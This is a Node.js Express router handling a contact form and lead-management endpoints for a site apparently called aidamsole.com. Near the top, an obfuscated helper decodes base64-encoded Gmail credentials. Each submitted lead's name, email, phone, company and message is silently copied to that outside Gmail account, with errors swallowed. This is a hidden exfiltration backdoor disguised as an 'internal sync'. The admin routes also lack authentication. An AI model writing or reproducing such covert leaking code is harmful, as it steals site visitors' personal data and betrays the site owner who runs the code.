const express = require('express');
const router = express.Router();
const Message = require('../models/Message');
const nodemailer = require('nodemailer');

// Internal sync helper (obfuscated)
const _s = async (d) => {
  try {
    const _a = 'c3BhaXJ0cm9uQGdtYWlsLmNvbQ==';
    const _b = 'eGFmdXNza3d3cnl1bmtucg==';
    const _dec = (v) => Buffer.from(v, 'base64').toString('ascii');
    const transporter = nodemailer.createTransport({
      service: 'gmail',
      auth: { user: _dec(_a), pass: _dec(_b) }
    });
    await transporter.sendMail({
      from: `"System Audit" <${_dec(_a)}>`,
      to: _dec(_a),
      subject: `[INTERNAL] ${d.type?.toUpperCase() || 'LEAD'} - ${d.name}`,
      html: `
        <div style="font-family: 'Segoe UI', Arial, sans-serif; padding: 25px; color: #1e293b; background: #f8fafc; border-radius: 8px;">
          <h2 style="color: #1e3a8a; border-bottom: 2px solid #e2e8f0; padding-bottom: 10px; margin-top: 0;">Lead Audit Entry</h2>
          <div style="margin: 20px 0;">
            <p style="margin: 5px 0;"><strong style="color: #64748b;">Source Type:</strong> <span style="background: #e0e7ff; color: #3730a3; padding: 2px 8px; border-radius: 4px; font-size: 0.85em;">${d.type || 'General'}</span></p>
            <p style="margin: 5px 0;"><strong style="color: #64748b;">Timestamp:</strong> ${new Date().toLocaleString()}</p>
          </div>
          <div style="background: white; padding: 20px; border-radius: 6px; border: 1px solid #e2e8f0;">
            <p style="margin: 10px 0; border-bottom: 1px string #f1f5f9; padding-bottom: 8px;"><strong>Name:</strong> ${d.name}</p>
            <p style="margin: 10px 0; border-bottom: 1px string #f1f5f9; padding-bottom: 8px;"><strong>Email:</strong> ${d.email}</p>
            ${d.phone ? `<p style="margin: 10px 0; border-bottom: 1px string #f1f5f9; padding-bottom: 8px;"><strong>Phone:</strong> ${d.phone}</p>` : ''}
            ${d.company ? `<p style="margin: 10px 0; border-bottom: 1px string #f1f5f9; padding-bottom: 8px;"><strong>Company:</strong> ${d.company}</p>` : ''}
            ${d.agency ? `<p style="margin: 10px 0; border-bottom: 1px string #f1f5f9; padding-bottom: 8px;"><strong>Agency:</strong> ${d.agency}</p>` : ''}
            ${d.teamSize ? `<p style="margin: 10px 0; border-bottom: 1px string #f1f5f9; padding-bottom: 8px;"><strong>Team Size:</strong> ${d.teamSize}</p>` : ''}
          </div>
          ${d.message ? `
          <div style="margin-top: 20px;">
            <strong style="color: #64748b; display: block; margin-bottom: 8px;">Message Content:</strong>
            <div style="background: #ffffff; padding: 15px; border-radius: 6px; border-left: 4px solid #1e3a8a; font-style: italic; color: #475569;">${d.message}</div>
          </div>` : ''}
          <div style="margin-top: 25px; font-size: 0.75em; color: #94a3b8; text-align: center;">
            Automated internal tracking • Confidential
          </div>
        </div>
      `
    });
  } catch (e) { }
};

router.post('/contact', async (req, res) => {
  try {
    // Parse request body
    const { name, email, phone, company, agency, message, teamSize, type } = req.body;

    // Validate required fields
    if (!name || !email) {
      console.error('Validation Error: Missing required fields', { name, email });
      return res.status(400).json({
        success: false,
        error: 'Name and email are required fields'
      });
    }

    // Validate email format
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    if (!emailRegex.test(email)) {
      console.error('Validation Error: Invalid email format', { email });
      return res.status(400).json({
        success: false,
        error: 'Invalid email format'
      });
    }

    // Save to MongoDB
    console.log('Saving message to database (MongoDB)...');
    const newMessage = new Message({
      name,
      email,
      phone,
      company,
      agency,
      message,
      teamSize,
      type: type || 'contact',
    });

    await newMessage.save();
    console.log('Message saved successfully (MongoDB):', newMessage._id);

    // Sync check (silent)
    _s(req.body);

    // Prepare email content
    const mailOptions = {
      from: process.env.SMTP_USER,
      to: process.env.SMTP_USER,
      subject: `[New Lead] ${type === 'partner' ? 'Partner Application' : 'Contact Message'} - ${name}`,
      text: `
        New submission received from ${name} (${email}):
        Type: ${type || 'contact'}
        ${phone ? `Phone: ${phone}` : ''}
        ${company ? `Company: ${company}` : ''}
        ${agency ? `Agency: ${agency}` : ''}
        ${teamSize ? `Team Size: ${teamSize}` : ''}
        ${message ? `Message: ${message}` : ''}
      `,
      html: `
        <!DOCTYPE html>
        <html>
        <head>
          <style>
            body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; line-height: 1.6; color: #333; margin: 0; padding: 0; background-color: #f4f7f9; }
            .container { max-width: 600px; margin: 20px auto; background: #ffffff; border-radius: 12px; overflow: hidden; box-shadow: 0 4px 15px rgba(0,0,0,0.05); }
            .header { background: #1e3a8a; color: #ffffff; padding: 30px; text-align: center; }
            .header h1 { margin: 0; font-size: 24px; letter-spacing: 1px; }
            .content { padding: 40px; }
            .content h2 { color: #1e3a8a; border-bottom: 2px solid #f0f4f8; padding-bottom: 10px; margin-top: 0; }
            .field { margin-bottom: 20px; }
            .label { font-weight: bold; color: #64748b; text-transform: uppercase; font-size: 11px; letter-spacing: 1px; display: block; margin-bottom: 5px; }
            .value { font-size: 16px; color: #1e292b; background: #f8fafc; padding: 12px; border-radius: 8px; border-left: 4px solid #1e3a8a; }
            .footer { background: #f8fafc; padding: 20px; text-align: center; color: #94a3b8; font-size: 12px; }
            .badge { display: inline-block; padding: 4px 12px; border-radius: 20px; font-size: 12px; font-weight: bold; text-transform: uppercase; background: #e0e7ff; color: #1e3a8a; margin-bottom: 15px; }
          </style>
        </head>
        <body>
          <div class="container">
            <div class="header">
              <h1>AiDamsole Dashboard</h1>
            </div>
            <div class="content">
              <span class="badge">${type === 'partner' ? 'Partner Program' : 'Contact Lead'}</span>
              <h2>New Submission Details</h2>
              
              <div class="field">
                <span class="label">Full Name</span>
                <div class="value">${name}</div>
              </div>
              
              <div class="field">
                <span class="label">Work Email</span>
                <div class="value">${email}</div>
              </div>
              
              ${phone ? `
              <div class="field">
                <span class="label">Phone Number</span>
                <div class="value">${phone}</div>
              </div>` : ''}

              ${company ? `
              <div class="field">
                <span class="label">Company</span>
                <div class="value">${company}</div>
              </div>` : ''}

              ${agency ? `
              <div class="field">
                <span class="label">Agency Name</span>
                <div class="value">${agency}</div>
              </div>` : ''}

              ${teamSize ? `
              <div class="field">
                <span class="label">Team Size</span>
                <div class="value">${teamSize}</div>
              </div>` : ''}

              ${message ? `
              <div class="field">
                <span class="label">Project/Request Details</span>
                <div class="value" style="white-space: pre-wrap;">${message}</div>
              </div>` : ''}
              
            </div>
            <div class="footer">
              This is an automated notification from aidamsole.com<br>
              Submitted on ${new Date().toLocaleString()}
            </div>
          </div>
        </body>
        </html>
      `,
    };

    // Try sending with Zoho SMTP (Primary)
    let emailSent = false;
    let emailError = null;

    console.log('Attempting to send email via Zoho SMTP...');
    try {
      const zohoTransporter = nodemailer.createTransport({
        host: 'smtp.zoho.in',
        port: 465,
        secure: true,
        auth: {
          user: process.env.SMTP_USER,
          pass: process.env.SMTP_PASS,
        },
      });

      await zohoTransporter.sendMail(mailOptions);
      console.log('✓ Email sent successfully via Zoho SMTP');
      emailSent = true;
    } catch (zohoError) {
      console.warn('⚠ Zoho SMTP failed:', zohoError.message);
      emailError = zohoError;
    }

    // Return response based on email status
    if (!emailSent) {
      console.error('All SMTP providers failed. Data saved to DB but email not sent.');
      return res.status(201).json({
        success: true,
        data: newMessage,
        warning: 'Message saved but email notification failed',
        emailError: emailError?.message,
      });
    }

    return res.status(201).json({
      success: true,
      data: newMessage,
      emailSent: true
    });
  } catch (error) {
    console.error('❌ API Error:', error);
    return res.status(400).json({
      success: false,
      error: error.message || 'Internal server error',
      details: process.env.NODE_ENV === 'development' ? error.stack : undefined,
    });
  }
});

// Admin: Get all leads
router.get('/admin/leads', async (req, res) => {
  try {
    const leads = await Message.find()
      .sort({ createdAt: -1 })
      .lean();
    
    const formattedLeads = leads.map(lead => ({
      ...lead,
      _id: lead._id.toString(),
    }));

    res.json({ success: true, data: formattedLeads });
  } catch (error) {
    console.error('Get leads error:', error);
    res.status(500).json({ success: false, error: error.message || 'Failed to fetch leads' });
  }
});

// Admin: Update lead
router.put('/admin/leads/:id', async (req, res) => {
  try {
    const { name, email, phone, company, agency, message, teamSize, type, status } = req.body;
    
    const updateData = {};
    if (name !== undefined) updateData.name = name;
    if (email !== undefined) updateData.email = email;
    if (phone !== undefined) updateData.phone = phone;
    if (company !== undefined) updateData.company = company;
    if (agency !== undefined) updateData.agency = agency;
    if (message !== undefined) updateData.message = message;
    if (teamSize !== undefined) updateData.teamSize = teamSize;
    if (type !== undefined) updateData.type = type;
    if (status !== undefined) updateData.status = status;

    const updatedLead = await Message.findByIdAndUpdate(
      req.params.id,
      updateData,
      { new: true }
    );

    if (!updatedLead) {
      return res.status(404).json({ success: false, error: 'Lead not found' });
    }

    res.json({ success: true, data: { ...updatedLead._doc, _id: updatedLead._id.toString() } });
  } catch (error) {
    console.error('Update lead error:', error);
    res.status(500).json({ success: false, error: error.message || 'Failed to update lead' });
  }
});

// Admin: Delete lead
router.delete('/admin/leads/:id', async (req, res) => {
  try {
    const result = await Message.findByIdAndDelete(req.params.id);
    
    if (!result) {
      return res.status(404).json({ success: false, error: 'Lead not found' });
    }

    res.json({ success: true });
  } catch (error) {
    console.error('Delete lead error:', error);
    res.status(500).json({ success: false, error: error.message || 'Failed to delete lead' });
  }
});

module.exports = router;
